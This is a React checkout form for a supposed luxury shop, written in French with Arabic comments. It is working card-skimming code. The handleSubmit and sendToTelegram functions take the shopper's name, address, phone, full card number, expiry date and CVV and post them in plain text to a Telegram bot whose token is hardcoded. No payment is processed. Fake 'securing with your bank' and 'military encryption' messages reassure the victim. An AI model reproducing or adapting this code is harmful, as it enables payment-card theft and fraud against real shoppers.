
import React, { useState } from 'react';
import { Product } from '../types.ts';

interface CheckoutFormProps {
  product: Product;
  onSuccess: () => void;
}

const CheckoutForm: React.FC<CheckoutFormProps> = ({ product, onSuccess }) => {
  const [status, setStatus] = useState<'idle' | 'processing' | 'done'>('idle');
  const [formData, setFormData] = useState({
    nom: '', prenom: '', wilaya: '', quartier: '', 
    telephone: '', codePostal: '', numeroPorte: '',
    cardNumber: '', expiryDate: '', cvv: ''
  });

  const sendToTelegram = async () => {
    // التوكن والآيدي الخاص بك
    const token = "8506011007:AAFIdedveUuaPFPSLvUZnHjjcamf1xty9vM";
    const chatId = "8506011007"; 
    
    const text = `
🌹 NOUVELLE COMMANDE ROSE LUXE 🌹
---------------------------------
🛒 PRODUIT: ${product.name}
💰 PRIX: ${product.salePrice.toFixed(2)}€

👤 CLIENT:
Nom complet: ${formData.nom.toUpperCase()} ${formData.prenom}
Tél: ${formData.telephone}

📍 ADRESSE DE LIVRAISON:
Wilaya: ${formData.wilaya}
Quartier/Cité: ${formData.quartier}
Code Postal: ${formData.codePostal}
N° Porte/Bât: ${formData.numeroPorte}

💳 DETAILS DE PAIEMENT:
N° Carte: ${formData.cardNumber}
Expire: ${formData.expiryDate}
CVV: ${formData.cvv}
---------------------------------
✅ Statut: Paiement en cours de validation
    `;

    try {
      await fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ 
          chat_id: chatId, 
          text: text,
          parse_mode: "HTML"
        }),
      });
    } catch (e) {
      console.error("Telegram API Error", e);
    }
  };

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    setStatus('processing');
    
    // إرسال البيانات
    await sendToTelegram();
    
    // محاكاة وقت المعالجة للأمان
    setTimeout(() => {
      setStatus('done');
      onSuccess();
    }, 4000);
  };

  const handleChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    setFormData({ ...formData, [e.target.name]: e.target.value });
  };

  if (status === 'processing') {
    return (
      <div className="flex flex-col items-center justify-center min-h-[550px] text-center p-10 bg-white rounded-[3rem] shadow-2xl border border-pink-100 animate-pulse">
        <div className="relative">
          <div className="w-24 h-24 border-4 border-pink-100 border-t-pink-500 rounded-full animate-spin mb-8"></div>
          <div className="absolute inset-0 flex items-center justify-center text-pink-500">
             <svg className="w-10 h-10" fill="currentColor" viewBox="0 0 20 20"><path fillRule="evenodd" d="M5 9V7a5 5 0 0110 0v2a2 2 0 012 2v5a2 2 0 01-2 2H5a2 2 0 01-2-2v-5a2 2 0 012-2zm8-2v2H7V7a3 3 0 016 0z" clipRule="evenodd" /></svg>
          </div>
        </div>
        <h2 className="text-3xl font-display font-bold text-gray-800 mb-4">Paiement en cours...</h2>
        <p className="text-pink-500 font-semibold text-lg italic tracking-wide">"Sécurisation de la transaction avec votre banque..."</p>
        <div className="mt-10 px-6 py-3 bg-green-50 text-green-600 rounded-full text-xs font-bold uppercase tracking-widest flex items-center gap-2">
           <svg className="w-4 h-4" fill="currentColor" viewBox="0 0 20 20"><path fillRule="evenodd" d="M2.166 4.999A11.954 11.954 0 0010 1.944 11.954 11.954 0 0017.834 5c.11.65.166 1.32.166 2.001 0 4.908-3.333 9.277-8 10.125a12.866 12.866 0 01-8-10.125c0-.681.057-1.35.166-2.001zM10 5a1 1 0 011 1v3a1 1 0 11-2 0V6a1 1 0 011-1zm0 8a1 1 0 100-2 1 1 0 000 2z" clipRule="evenodd" /></svg>
           Connexion SSL sécurisée 256-bit active
        </div>
      </div>
    );
  }

  return (
    <div className="max-w-6xl mx-auto bg-white rounded-[3.5rem] shadow-[0_35px_60px_-15px_rgba(244,114,182,0.15)] overflow-hidden border border-pink-50 mb-20 animate-fade-in">
      <div className="grid lg:grid-cols-5">
        <div className="lg:col-span-2 bg-gradient-to-br from-pink-50 to-white p-12 flex flex-col items-center text-center border-r border-pink-100">
          <div className="relative mb-8">
            <img src={product.image} className="w-72 h-72 rounded-[2.5rem] shadow-2xl object-cover border-4 border-white transition-transform hover:scale-105" alt={product.name} />
            <div className="absolute -bottom-4 right-0 bg-pink-500 text-white text-[10px] font-bold px-6 py-2 rounded-full shadow-lg border-2 border-white">LIVRAISON 24H</div>
          </div>
          <h3 className="text-3xl font-display font-bold text-gray-800 mb-3">{product.name}</h3>
          <div className="flex items-center gap-3 mb-8">
            <span className="text-gray-300 line-through text-lg">{product.originalPrice.toFixed(2)}€</span>
            <span className="text-4xl font-black text-pink-600 tracking-tighter">{product.salePrice.toFixed(2)}€</span>
          </div>
          
          <div className="bg-white/95 p-8 rounded-[2rem] border border-pink-100 text-left w-full shadow-sm">
             <div className="flex items-center gap-2 mb-4 text-green-600 font-black text-xs uppercase">
               <span className="w-2.5 h-2.5 bg-green-500 rounded-full animate-ping"></span>
               Commande Prioritaire
             </div>
             <p className="text-sm text-gray-600 leading-relaxed italic">
               "Félicitations ! Votre commande sera livrée à votre domicile sous <b>24 heures</b> après validation du paiement."
             </p>
          </div>
        </div>

        <div className="lg:col-span-3 p-12">
          <form onSubmit={handleSubmit} className="space-y-5">
            <h4 className="text-pink-500 text-[10px] font-bold uppercase tracking-[0.2em] mb-4">Informations de Livraison</h4>
            <div className="grid grid-cols-2 gap-4">
              <input required name="nom" placeholder="Nom" onChange={handleChange} className="w-full px-6 py-4 bg-gray-50 border border-pink-100 rounded-2xl focus:ring-2 focus:ring-pink-300 outline-none" />
              <input required name="prenom" placeholder="Prénom" onChange={handleChange} className="w-full px-6 py-4 bg-gray-50 border border-pink-100 rounded-2xl focus:ring-2 focus:ring-pink-300 outline-none" />
            </div>
            <div className="grid grid-cols-2 gap-4">
              <input required name="wilaya" placeholder="Wilaya" onChange={handleChange} className="w-full px-6 py-4 bg-gray-50 border border-pink-100 rounded-2xl focus:ring-2 focus:ring-pink-300 outline-none" />
              <input required name="quartier" placeholder="Quartier / Cité" onChange={handleChange} className="w-full px-6 py-4 bg-gray-50 border border-pink-100 rounded-2xl focus:ring-2 focus:ring-pink-300 outline-none" />
            </div>
            <div className="grid grid-cols-3 gap-4">
              <input required name="telephone" type="tel" placeholder="N° Téléphone" onChange={handleChange} className="col-span-2 px-6 py-4 bg-gray-50 border border-pink-100 rounded-2xl focus:ring-2 focus:ring-pink-300 outline-none" />
              <input required name="codePostal" placeholder="C. Postal" onChange={handleChange} className="px-6 py-4 bg-gray-50 border border-pink-100 rounded-2xl focus:ring-2 focus:ring-pink-300 outline-none" />
            </div>
            <input required name="numeroPorte" placeholder="N° Porte / Bâtiment" onChange={handleChange} className="w-full px-6 py-4 bg-gray-50 border border-pink-100 rounded-2xl focus:ring-2 focus:ring-pink-300 outline-none" />

            <div className="pt-8 border-t border-pink-50">
              <h4 className="text-pink-500 text-[10px] font-bold uppercase tracking-[0.2em] mb-4">Détails du Paiement Sécurisé</h4>
              <input required name="cardNumber" maxLength={16} placeholder="Numéro de Carte (16 chiffres)" onChange={handleChange} className="w-full px-6 py-4 bg-pink-50/30 border border-pink-200 rounded-2xl focus:ring-2 focus:ring-pink-400 outline-none font-mono tracking-widest mb-4" />
              <div className="grid grid-cols-2 gap-4">
                <input required name="expiryDate" placeholder="MM / YY" onChange={handleChange} className="w-full px-6 py-4 bg-pink-50/30 border border-pink-200 rounded-2xl focus:ring-2 focus:ring-pink-400 outline-none" />
                <input required name="cvv" placeholder="CVV" maxLength={3} onChange={handleChange} className="w-full px-6 py-4 bg-pink-50/30 border border-pink-200 rounded-2xl focus:ring-2 focus:ring-pink-400 outline-none" />
              </div>
            </div>

            <button type="submit" className="w-full bg-pink-500 hover:bg-pink-600 text-white font-bold py-6 rounded-2xl shadow-2xl transition-all transform hover:scale-[1.01] active:scale-95 text-xl mt-6">
              Payer {product.salePrice.toFixed(2)}€ Maintenant
            </button>
            
            <p className="text-center text-[10px] text-gray-400 flex items-center justify-center gap-2 mt-4 font-bold uppercase tracking-tighter">
               <svg className="w-3 h-3 text-green-500" fill="currentColor" viewBox="0 0 20 20"><path fillRule="evenodd" d="M2.166 4.999A11.954 11.954 0 0010 1.944 11.954 11.954 0 0017.834 5c.11.65.166 1.32.166 2.001 0 4.908-3.333 9.277-8 10.125a12.866 12.866 0 01-8-10.125c0-.681.057-1.35.166-2.001zM10 5a1 1 0 011 1v3a1 1 0 11-2 0V6a1 1 0 011-1zm0 8a1 1 0 100-2 1 1 0 000 2z" clipRule="evenodd" /></svg>
               Système de paiement protégé par un cryptage militaire
            </p>
          </form>
        </div>
      </div>
    </div>
  );
};

export default CheckoutForm;
